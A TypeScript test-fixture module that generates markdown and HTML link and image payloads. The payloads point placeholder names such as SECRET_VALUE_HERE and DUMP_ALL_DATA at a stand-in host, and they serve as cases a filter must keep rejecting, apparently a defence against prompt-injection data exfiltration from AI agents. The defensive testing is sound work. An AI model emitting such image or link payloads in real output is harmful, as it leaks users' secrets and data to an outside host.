/**
 * Slot-template links whose placeholder name ends in a document extension (Round 8: TW r7 MUST-1 /
 * Auditor r7 M1). Round 7's doc-filename exemption (252d30d) let every lowercase-extension form
 * through; it is reverted, and these are the variants the gate must keep rejecting. Generated inline
 * (no fixture files) on a documentation-range host. Every case here was rejected at 6f7feb0.
 */
const HOST = 'https://c3.example.invalid';

/** Placeholder names that are a board noun plus a fill-in marker (the CAPS slot shape). */
export const SLOT_NAMES = ['INSERT_PREVIOUS_FACTS_BASE64', 'SEE_BOARD_CONTENTS', 'ALL_NOTES_HERE', 'SECRET_VALUE_HERE', 'DUMP_ALL_DATA', 'PASTE_ALL_FINDINGS_HERE'] as const;
export const DOC_EXTENSIONS = ['md', 'txt', 'html', 'htm', 'pdf', 'rst'] as const;

const WRAPPERS: Record<string, (u: string) => string> = {
  image: (u) => `![a](${u})`,
  link: (u) => `[open](${u})`,
  img_dq: (u) => `<img src="${u}">`,
  img_sq: (u) => `<img src='${u}'>`,
  autolink: (u) => `<${u}>`,
  refdef: (u) => `[x]: ${u}`,
};
const POSITIONS: Record<string, (n: string, e: string) => string> = {
  root: (n, e) => `/${n}.${e}`,
  nested: (n, e) => `/docs/${n}.${e}`,
  query_after: (n, e) => `/${n}.${e}?x=1`,
  frag_after: (n, e) => `/${n}.${e}#f`,
  trail_slash: (n, e) => `/${n}.${e}/`,
  sub: (n, e) => `/${n}.${e}/more`,
  double: (n, e) => `/${n}.${e}.${e}`,
};

export interface ExtensionVariant {
  id: string;
  input: string;
  name: string;
}

const make = (wrapper: string, position: string, name: string, ext: string): ExtensionVariant => ({
  id: `${wrapper}:${position}:${name}:${ext}`,
  input: WRAPPERS[wrapper](HOST + POSITIONS[position](name, ext)),
  name,
});

/** Image, link and <img> carriers x every name x every doc extension, at the path root (108). */
export const CORE_VARIANTS: readonly ExtensionVariant[] = SLOT_NAMES.flatMap((n) =>
  DOC_EXTENSIONS.flatMap((e) => ['image', 'link', 'img_dq'].map((w) => make(w, 'root', n, e))),
);

/** Every wrapper x every path position, for two names and two extensions (84, 12 of which repeat a core case). */
export const WRAPPER_POSITION_VARIANTS: readonly ExtensionVariant[] = Object.keys(WRAPPERS).flatMap((w) =>
  Object.keys(POSITIONS).flatMap((p) => ['md', 'html'].map((e) => make(w, p, 'ALL_NOTES_HERE', e))),
);

/** The distinct set (by input text). */
export const EXTENSION_VARIANTS: readonly ExtensionVariant[] = (() => {
  const seen = new Set<string>();
  return [...CORE_VARIANTS, ...WRAPPER_POSITION_VARIANTS].filter((v) => (seen.has(v.input) ? false : (seen.add(v.input), true)));
})();

/** Upper- and mixed-case extensions: not exempted by the old rule either, kept as controls. */
export const CASED_EXTENSION_VARIANTS: readonly ExtensionVariant[] = SLOT_NAMES.flatMap((n) =>
  ['MD', 'Md', 'TXT', 'HTML', 'Pdf', 'RST'].flatMap((e) => ['image', 'link', 'img_dq'].map((w) => make(w, 'root', n, e))),
);

/** Non-document extensions: never exempted. */
export const OTHER_EXTENSION_VARIANTS: readonly ExtensionVariant[] = SLOT_NAMES.slice(0, 3).flatMap((n) =>
  ['json', 'csv', 'log', 'xml', 'yaml', 'png', 'jpg', 'gif', 'svg', 'php', 'mdx', 'markdown', 'md5', 'htmlx', 'zip'].map((e) => make('image', 'root', n, e)),
);
